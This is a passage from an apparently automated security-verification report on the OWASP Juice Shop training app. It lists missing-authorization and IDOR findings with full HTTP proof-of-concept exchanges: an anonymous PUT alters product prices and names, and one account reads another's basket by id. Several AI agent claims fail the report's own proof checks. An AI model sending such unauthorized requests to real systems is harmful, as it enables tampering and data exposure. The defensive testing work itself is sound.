- **Limits:** cited requests only, on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-1 | 201, 256 bytes |
| **3** | `GET /api/Products/59` | account-1 | 200, 256 bytes |
| **4** | `PUT /api/Products/59` | anonymous | 200, 258 bytes |
| **5** | `GET /api/Products/59` | account-1 | 200, 258 bytes |

##### Evidence images

![Evidence image evidence/T-075-a5df845cfa46791f-missing-authorization-on-product-update-and-basket-item-http-1.png](evidence/T-075-a5df845cfa46791f-missing-authorization-on-product-update-and-basket-item-http-1.png)

![Evidence image evidence/T-075-a5df845cfa46791f-missing-authorization-on-product-update-and-basket-item-http-2.png](evidence/T-075-a5df845cfa46791f-missing-authorization-on-product-update-and-basket-item-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-075-a5df845cfa46791f-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out mark 1, which is not in the answer shown of step 4.

```text
Test agent's account: Account-1 created a product (id 59) and confirmed it via GET. An unauthenticated request then sent PUT /api/Products/59 changing name and price with no credentials, and the change succeeded (200 OK). Account-1's subsequent GET shows the attacker-supplied values persisted, proving anonymous callers can modify any product.
```

**Normal request · step 2** · `POST /api/Products` as account-1 → 201, 256 bytes

```text
Test agent: Account-1 creates test product
```

```http
POST /api/Products HTTP/1.1

{"name":"vrfaed9cc0871ed6e90","description":"test product","price":10}

HTTP/1.1 201 Created
location: /api/Products/59
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":59,"name":"vrfaed9cc0871ed6e90","description":"test product","price":10,"updatedAt":"2026-12-28T00:02:18.613Z","createdAt":"2026-12-28T00:02:18.613Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/59` as account-1 → 200, 256 bytes

```text
Test agent: Account-1 reads back its product before the attack
```

```http
GET /api/Products/59 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":59,"name":"vrfaed9cc0871ed6e90","description":"test product","price":10,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-28T00:02:18.613Z","updatedAt":"2026-12-28T00:02:18.613Z","deletedAt":null}}
```

**Attack · step 4** · `PUT /api/Products/59` as anonymous → 200, 258 bytes

```text
Test agent: Unauthenticated PUT changes the product's name and price
```

```http
PUT /api/Products/59 HTTP/1.1

{"name":"vrfaed9cc08d172f00c","price":9999}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":59,"name":"vrfaed9cc08d172f00c","description":"test product","price":9999,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-28T00:02:18.613Z","updatedAt":"2026-12-28T00:02:28.047Z","deletedAt":null}}
```

**Outcome · step 5** · `GET /api/Products/59` as account-1 → 200, 258 bytes

```text
Test agent: Account-1's read-back shows the attacker's change persisted
```

```http
GET /api/Products/59 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":59,"name":"vrfaed9cc08d172f00c","description":"test product","price":9999,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-28T00:02:18.613Z","updatedAt":"2026-12-28T00:02:28.047Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — A request without a login changed a record that account-1 created; account-1's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "Unauthenticated PUT to /api/Products/:id can modify a product created by account-1 because the isAuthorized guard is missing on the finale endpoint."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-075-a5df845cfa46791f-exchanges.json`, `evidence/T-075-a5df845cfa46791f-poc.har`, `evidence/T-075-a5df845cfa46791f-missing-authorization-on-product-update-and-basket-item-h…`, `evidence/T-075-a5df845cfa46791f-missing-authorization-on-product-update-and-basket-item-h…`

<a id="t-077"></a>
#### 🟥 T-077 · Product update route lacks authentication and role check — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-28 00:22 CET | [F-077](../assessment/appsec-assessment-juice-shop-standard.html#t-077) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-1 created.

- ✓ **Access shown:** without login got the answer (step 5).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-077; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target.
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, The browser read neither the cited resource nor another response with a selected value that carries the finding's marker, or the page did not show it.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-1 | 201, 259 bytes |
| **3** | `GET /api/Products/57` | account-1 | 200, 259 bytes |
| **5** | `PUT /api/Products/57` | anonymous | 200, 259 bytes |
| **6** | `GET /api/Products/57` | account-1 | 200, 259 bytes |
| 9 | `GET /api/Products/57` | account-1 | 200, 259 bytes |

##### Evidence images

![Evidence image evidence/T-077-662d1bc7a5ddf7f7-product-update-route-lacks-authentication-and-role-check-http-1.png](evidence/T-077-662d1bc7a5ddf7f7-product-update-route-lacks-authentication-and-role-check-http-1.png)

![Evidence image evidence/T-077-662d1bc7a5ddf7f7-product-update-route-lacks-authentication-and-role-check-http-2.png](evidence/T-077-662d1bc7a5ddf7f7-product-update-route-lacks-authentication-and-role-check-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-077-662d1bc7a5ddf7f7-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated PUT request to /api/Products/57 changed the description (and price) of a product owned by account-1, without presenting any credentials, proving the update route lacks an authorization check.
```

**Normal request · step 2** · `POST /api/Products` as account-1 → 201, 259 bytes

```text
Test agent: account-1 creates a product it owns
```

```http
POST /api/Products HTTP/1.1

{"name":"vrf784b9026-test","description":"vrf784b90265cd64fe7","price":1}

HTTP/1.1 201 Created
location: /api/Products/57
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"vrf784b9026-test","description":"vrf784b90265cd64fe7","price":1,"updatedAt":"2026-12-27T23:21:38.380Z","createdAt":"2026-12-27T23:21:38.380Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/57` as account-1 → 200, 259 bytes

```text
Test agent: account-1 reads back its product, marker visible
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"vrf784b9026-test","description":"vrf784b90265cd64fe7","price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-27T23:21:38.380Z","updatedAt":"2026-12-27T23:21:38.380Z","deletedAt":null}}
```

**Attack · step 5** · `PUT /api/Products/57` as anonymous → 200, 259 bytes

```text
Test agent: Unauthenticated PUT changes the product's description/price
⟦PUT /api/Products/57 HTTP/1.1⟧: request sent with no authentication
```

```http
⟦PUT /api/Products/57 HTTP/1.1⟧

{"price":1,"description":"vrf784b9026d2989838"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"vrf784b9026-test","description":"vrf784b9026d2989838","price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-27T23:21:38.380Z","updatedAt":"2026-12-27T23:21:52.232Z","deletedAt":null}}
```

**Outcome · step 6** · `GET /api/Products/57` as account-1 → 200, 259 bytes

```text
Test agent: account-1 reads back the product and sees the attacker's change persisted
⟦"description":"vrf784b9026d2989838"⟧: owner now sees the unauthenticated change
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"vrf784b9026-test",⟦"description":"vrf784b9026d2989838"⟧,"price":1,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-27T23:21:38.380Z","updatedAt":"2026-12-27T23:21:52.232Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses. Request entries without a recorded response: 1.
- **Result** — A request without a login changed a record that account-1 created; account-1's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "PUT /api/Products/:id lacks auth check, allowing unauthenticated price change on another account's product."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-077-662d1bc7a5ddf7f7-exchanges.json`, `evidence/T-077-662d1bc7a5ddf7f7-poc.har`, `evidence/T-077-662d1bc7a5ddf7f7-product-update-route-lacks-authentication-and-role-check-…`, `evidence/T-077-662d1bc7a5ddf7f7-product-update-route-lacks-authentication-and-role-check-…` · [test details](#details-t-077)

<a id="t-071"></a>
#### 🟦 T-071 · Encryption key files are served without authentication or role — server.ts:301

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2026-12-27 23:25 CET | [F-071](../assessment/appsec-assessment-juice-shop-standard.html#t-071) |

Runtime test: no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

**What the test showed:** Missing authorization not confirmed, although without a login, GET /encryptionkeys/jwt.pub returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 9, identical as compared in code (step 11).
- ✓ **Control:** random path next to it, without login: 404 (step 12), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-071; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| 5 | `GET /encryptionkeys/jwt.pub` | account-1 | 200, 248 bytes |
| **8** | `GET /encryptionkeys/jwt.pub` | admin-1 | 200, 248 bytes |
| **9** | `GET /encryptionkeys/jwt.pub` | account-1 | 200, 248 bytes |
| **10** | `GET /encryptionkeys/jwt.pub` | account-2 | 200, 248 bytes |
| **11** | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| **12** | `GET /encryptionkeys/vrfbbe7f2af932c318b` | anonymous | 404, 1074 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-071-e6d955137d1a3c08-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An anonymous, unauthenticated GET to /encryptionkeys/jwt.pub returns the full key file with status 200, identical to the response seen by signed-in admin and normal accounts, showing the route enforces no authentication or role check before serving key material.
```

**Normal request · step 8** · `GET /encryptionkeys/jwt.pub` as admin-1 → 200, 248 bytes

```text
Test agent: Admin account requests the key file and receives it (200).
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 9** · `GET /encryptionkeys/jwt.pub` as account-1 → 200, 248 bytes

```text
Test agent: Normal account-1 requests the key file and receives the identical response (200).
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 10** · `GET /encryptionkeys/jwt.pub` as account-2 → 200, 248 bytes

```text
Test agent: Normal account-2 requests the key file and receives the identical response (200).
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 11** · `GET /encryptionkeys/jwt.pub` as anonymous → 200, 248 bytes

```text
Test agent: Unauthenticated request (no credentials) to the same key file also returns 200 with identical content.
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**Control · step 12** · `GET /encryptionkeys/vrfbbe7f2af932c318b` as anonymous → 404, 1074 bytes

```text
Test agent: Unauthenticated request to a random nonexistent path under the same route returns 404, confirming the 200 for jwt.pub i…
```

```http
GET /encryptionkeys/vrfbbe7f2af932c318b HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/encryptionkeys/jwt.pub` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /encryptionkeys/jwt.pub
Responses  crafted 200, 248 B · 404, 1074 B

the agent said: "The key file route serves key material without requiring any authentication or privileged role."
verdict not accepted: a confirmed verdict must cite at least two steps in proof_steps
verdict not accepted: declare an access-control plan using an operator-supplied test resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-071-e6d955137d1a3c08-exchanges.json`, `evidence/T-071-e6d955137d1a3c08-poc.har`, `evidence/T-071-e6d955137d1a3c08-encryption-key-files-are-served-without-authentication-or…`, `evidence/T-071-e6d955137d1a3c08-encryption-key-files-are-served-without-authentication-or…` · [test details](#details-t-071)

<a id="t-061"></a>
#### 🟦 T-061 · Review update lacks ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-27 23:48 CET | [F-061](../assessment/appsec-assessment-juice-shop-standard.html#t-061) |

Runtime test: no result. Agent's assessment: Source confirms the vulnerable route PATCH /rest/products/reviews (routes/updateProductReviews.ts:18) takes body _id/message and updates via db.reviewsCollection.update with multi:true, with no author comparison against the authenticated u….

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/products/reviews` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: Source confirms the vulnerable route PATCH /rest/products/reviews (routes/updateProductReviews.ts:18) takes body _id/message and updates via db.reviewsCollection.update with multi:true, with no author comparison against….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/reviews

the agent said: "Account-1 can overwrite account-2's review message via PATCH /rest/products/reviews without ownership check"
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-639` · [test details](#details-t-061)

<a id="t-050"></a>
#### 🟦 T-050 · Basket read, checkout and coupon not bound to caller — routes/basket.ts:19

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-27 23:49 CET | [F-050](../assessment/appsec-assessment-juice-shop-standard.html#t-050) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 5 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **6** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **7** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |
| **8** | `GET /rest/basket/2` | anonymous | 401, 972 bytes |
| **9** | `GET /rest/basket/3` | account-1 | 200, 793 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-050-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 6** (owner reads its record) · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-27T21:14:58.831Z"
```

**Normal request · step 9** (owner reads its record) · `GET /rest/basket/3` as account-1 → 200, 793 bytes

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-27T21:14:58.831Z"
```

**Attack · step 7** (another account reads the owner's record) · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```text
Compared with the normal request in step 9: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-27T21:14:58.831Z"
```

**Control · step 8** (without login) · `GET /rest/basket/2` as anonymous → 401, 972 bytes

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Visible text: UnauthorizedError: No Authorization header was found OWASP Juice Shop (Express ^4.22.1) 401 UnauthorizedError: No Authorization header was found
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket list….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "GET /rest/basket/:id returns the basket regardless of whether the caller owns it, allowing account-1 to read account-2's basket and vice versa."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-050-poc.har`, `evidence/T-050-basket-read-checkout-and-coupon-not-bound-to-caller-http-1.png` · [test details](#details-t-050)

<a id="t-068"></a>
#### 🟦 T-068 · IDOR / broken object-level authorization — server.ts:640

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-27 23:52 CET | [F-068](../assessment/appsec-assessment-juice-shop-standard.html#t-068) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 3 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **4** | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| **5** | `GET /rest/basket/2` | account-2 | 200, 793 bytes |
| **6** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **7** | `GET /rest/basket/2` | anonymous | 401, 972 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-068-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 4, which is not an exact quote from its recorded answer; the excerpt of step 5, which is not an exact quote from its recorded answer; the excerpt of step 6, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 6.

```text
Test agent's account: An authenticated user (account-1) requested another user's (account-2) shopping basket by guessing/incrementing the numeric id and received the full basket contents identical to what the owner sees, while an unauthenticated request to the same URL was rejected. This proves the basket endpoint checks only that a caller is logged in, not that the caller owns the basket.
```

**Normal request · step 4** · `GET /rest/basket/1` as account-1 → 200, 1994 bytes

```text
Test agent: account-1 reads its own basket (id 1)
```

```http
GET /rest/basket/1 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Normal request · step 5** · `GET /rest/basket/2` as account-2 → 200, 793 bytes

```text
Test agent: account-2 reads its own basket (id 2)
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 6** · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```text
Test agent: account-1 requests account-2's basket (id 2) and gets the identical response
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 7** · `GET /rest/basket/2` as anonymous → 401, 972 bytes

```text
Test agent: Same request without login is rejected with 401
```

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

UnauthorizedError: No Authorization header was found
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 6 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket list….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "GET /rest/basket/:id lacks ownership check; account-2 can read account-1's basket by id and vice versa."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-068-poc.har`, `evidence/T-068-idor-broken-object-level-authorization-http-1.png`, `evidence/T-068-idor-broken-object-level-authorization-http-2.png` · [test details](#details-t-068)

<a id="t-069"></a>
#### 🟦 T-069 · Basket checkout lacks owner check

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

**Review** Technical QA needs attention

Runtime test: no result. Agent's assessment: The accepted access-control plan requires a write that creates an owner's test basket record carrying the finding's marker, then a cross-account checkout of that marker-bearing record, to prove the owner-check bypass per VER-014 and the wr….

**Limits:** 2 of 2 locations tested. Undecided at `routes/order.ts:35`, `server.ts:641`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-069)

##### 🟦 Location routes/order.ts:35 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-27 23:54 CET | [F-069](../assessment/appsec-assessment-juice-shop-standard.html#t-069) |

Runtime test: no result. Agent's assessment: The accepted access-control plan requires a write that creates an owner's test basket record carrying the finding's marker, then a cross-account checkout of that marker-bearing record, to prove the owner-check bypass per VER-014 and the wr….

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| 2 | `GET /rest/basket/2` | account-2 | 200, 793 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The accepted access-control plan requires a write that creates an owner's test basket record carrying the finding's marker, then a cross-account checkout of that marker-bearing record, to prove the owner-check bypass pe….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "account-1 can checkout account-2's basket by id, consuming it despite not owning it"
```

</details>

Cross-run key `routes/order.ts|CWE-639` · files: `evidence/T-069-42d1ea57ec49c705-poc.har`

##### 🟦 Location server.ts:641

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-28 00:59 CET | [F-069](../assessment/appsec-assessment-juice-shop-standard.html#t-069) |

Runtime test: no result. Agent's assessment: No evidenced route exists to create a basket resource with the required marker (no /api/Baskets POST found in server.ts route registrations; only test file references).

- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/checkout` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: No evidenced route exists to create a basket resource with the required marker (no /api/Baskets POST found in server.ts route registrations; only test file references).

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/checkout

the agent said: "Checkout route lacks ownership check: account-1 can checkout account-2's basket, consuming it despite not owning it."
```

</details>

Cross-run key `routes/order.ts|CWE-639`

<a id="t-070"></a>
#### 🟦 T-070 · Basket coupon update lacks ownership check on basket id

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

**Review** Technical QA needs attention

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

**Limits:** 2 of 2 locations tested. Undecided at `routes/coupon.ts:18`, `server.ts:642`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-070)

##### 🟦 Location routes/coupon.ts:18 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-27 23:57 CET | [F-070](../assessment/appsec-assessment-juice-shop-standard.html#t-070) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id/coupon/:coupon` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id/coupon/:coupon

the agent said: "Account-1 can set coupon on account-2's basket via PUT /rest/basket/:id/coupon/:coupon without ownership check."
```

</details>

Cross-run key `routes/coupon.ts|CWE-639` · files: `evidence/T-070-20867fc36fab4824-poc.har`, `evidence/T-070-20867fc36fab4824-basket-coupon-update-lacks-ownership-check-on-basket-id-h…`

##### 🟦 Location server.ts:642

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-28 01:02 CET | [F-070](../assessment/appsec-assessment-juice-shop-standard.html#t-070) |

Runtime test: no result. Agent's assessment: The finding requires PUT /rest/basket/:id/coupon/:coupon using another account's basket id.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
